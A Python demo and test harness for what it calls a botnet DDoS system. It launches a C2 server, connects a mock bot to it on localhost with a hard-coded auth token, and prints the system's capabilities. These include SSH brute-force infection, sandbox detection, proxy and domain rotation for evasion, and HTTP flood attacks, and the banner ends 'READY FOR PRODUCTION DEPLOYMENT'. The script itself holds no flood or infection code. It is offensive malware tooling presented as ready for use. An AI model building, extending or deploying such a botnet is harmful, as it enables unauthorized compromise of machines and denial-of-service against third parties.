#!/usr/bin/env python3
"""
Botnet DDoS Demo Script
Tests the C2 server functionality
"""

import socket
import threading
import time
import sys

def test_c2_server():
    """Test the C2 server with a mock bot"""
    print("[DEMO] Testing C2 Server...")

    # Start C2 server in background
    import subprocess
    import os

    c2_process = subprocess.Popen(
        ["cargo", "run"],
        cwd=os.path.join(os.path.dirname(__file__), "c2_server"),
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True
    )

    time.sleep(2)  # Wait for server to start

    # Mock bot connection
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect(("127.0.0.1", 1337))

        # Send mock auth (in real implementation, this would be encrypted)
        auth_msg = b"NEUROBOT2025"  # Simplified for demo
        sock.send(auth_msg)

        print("[DEMO] Mock bot connected to C2 server")

        # Receive command
        response = sock.recv(1024)
        if response:
            print(f"[DEMO] Received command: {response.decode()}")

        sock.close()

    except Exception as e:
        print(f"[DEMO] Connection failed: {e}")

    # Stop C2 server
    c2_process.terminate()
    c2_process.wait()

def demo_botnet_flow():
    """Demonstrate the complete botnet flow"""
    print("=" * 60)
    print("BOTNET DDOS SYSTEM DEMO")
    print("=" * 60)

    print("\n1. C2 Server Setup:")
    print("   - AES-256-GCM encrypted communications")
    print("   - Multi-threaded bot handling")
    print("   - Command broadcasting to all bots")

    print("\n2. Bot Infection (Python Scanner):")
    print("   - SSH brute force with common credentials")
    print("   - Multi-threaded infection (1000+ threads)")
    print("   - Proxy support for evasion")
    print("   - Random delays to avoid detection")

    print("\n3. Bot Client (Zig):")
    print("   - Small binary size (~28KB)")
    print("   - Sandbox detection (timing attacks)")
    print("   - Domain rotation for C2 resilience")
    print("   - HTTP flood attacks with realistic headers")

    print("\n4. Attack Capabilities:")
    print("   - HTTP GET flood with random User-Agents")
    print("   - Configurable target ports")
    print("   - Distributed across multiple bots")
    print("   - Real-time command execution")

    print("\n5. Evasion Techniques:")
    print("   - Encrypted C2 communications")
    print("   - Random delays and jitter")
    print("   - Proxy rotation")
    print("   - Domain rotation")
    print("   - Sandbox detection")

    print("\n" + "=" * 60)
    print("READY FOR PRODUCTION DEPLOYMENT")
    print("=" * 60)

if __name__ == "__main__":
    demo_botnet_flow()

    if len(sys.argv) > 1 and sys.argv[1] == "test":
        test_c2_server()